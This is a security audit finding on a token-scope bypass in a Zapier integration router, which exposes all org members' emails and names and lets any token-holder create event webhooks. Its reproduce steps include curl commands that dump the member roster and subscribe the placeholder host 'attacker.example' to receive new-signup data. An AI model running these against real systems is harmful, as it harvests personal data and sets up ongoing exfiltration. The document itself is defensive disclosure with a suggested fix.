# VULN-011 — Zapier integration ignores the API token's `rights` → member-PII read + event-exfiltration webhooks

- **Severity:** Medium
- **CVSS 3.1:** 6.5 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N` (PR:L = possession of any org API token)
- **Confidence:** 9/10
- **Raw finding:** F-37 (token-rights-blind class, distinct router from VULN-010)
- **Category:** Broken function-level authorization / token-scope bypass (CWE-863) + PII disclosure
- **Location:** `apps/api/src/routers/integrations/zapier.py:72-78` (`_zapier_context`), `:222-255` (`zapier_list_users`), `:291-356` (`POST /subscriptions`)
- **Status:** CONFIRMED, reachable given an org API token (Pro gate void in OSS).

## Description

Every Zapier handler authorizes through one dependency that checks only token-ness and plan — never the token's `rights`:

```python
# apps/api/src/routers/integrations/zapier.py:72-78
async def _zapier_context(current_user=Depends(get_current_user), db_session=…):
    api_user = _require_api_token(current_user)          # only: is it an APITokenUser?
    await _require_pro_plan(api_user.org_id, db_session) # only: Pro+ (a no-op in OSS)
    return api_user, db_session
```
No handler calls `authorization_verify_api_token_permissions`. `zapier_list_users` (`:222-255`) returns `email`/`username`/`first_name`/`last_name` for **every** org member (`ZapierUserItem`, `:100-107`). `POST /subscriptions` (`:291-356`) creates a `WebhookEndpoint(source="zapier")` from a caller-supplied `target_url` for events like `user_signed_up`. There is **no `users` rights bucket at all** in the token model, so a token can never *legitimately* be scoped to read users — yet `/zapier/users` hands the roster over. In OSS `_require_pro_plan` → `plan_meets_requirement(..., "pro")` returns True, so any valid org token works regardless of plan.

**Correction to the raw finding:** the subscription `target_url` **is** SSRF-validated — `_validate_webhook_url(payload.target_url)` (`:314`) runs the shared SSRF guard. The residual is the rights-scope bypass + member-email disclosure + a durable event-exfil channel, not SSRF.

## Root cause

`_zapier_context` omits per-resource `rights` enforcement (unlike usergroups/assignments), and the Pro gate it does apply is void in OSS. Member email is included in the roster projection with no gate.

## Reproduce steps

```bash
# roster with every member's email, from a token with any (or minimal) rights:
curl -H "Authorization: Bearer lh_<narrow_token>" https://TARGET/api/v1/integrations/zapier/users
# durable future-signup PII exfil (target_url is SSRF-checked, so must be a public host):
curl -H "Authorization: Bearer lh_<narrow_token>" -H 'Content-Type: application/json' \
     -d '{"target_url":"https://attacker.example/collect","event":"user_signed_up"}' \
     https://TARGET/api/v1/integrations/zapier/subscriptions
```

## Exploitation scenario

- **Access needed:** any valid org API token (admin-minted; scope irrelevant).
- **Gain:** confidentiality breach of all members' PII (email/username/names) from a token the org may have scoped down for a third party, plus a durable exfil webhook that forwards each new member's email/username to an attacker host.

## Impact assessment

Same token-scope-bypass class as VULN-010, but a separate router needing its own fix, and it directly leaks member emails — a ready-made phishing/credential-stuffing list, amplified by F-35 (auth-posture recon) and VULN-008 (rate-limit bypass). Confused-deputy: presupposes an admin issued a token.

## Suggested fix

Enforce the token's `rights` per resource in `_zapier_context` / each handler (mirror the usergroups/assignments routers); gate `/users` behind a real permission or drop `email` from the response; require an explicit webhook/automation right for subscription creation.
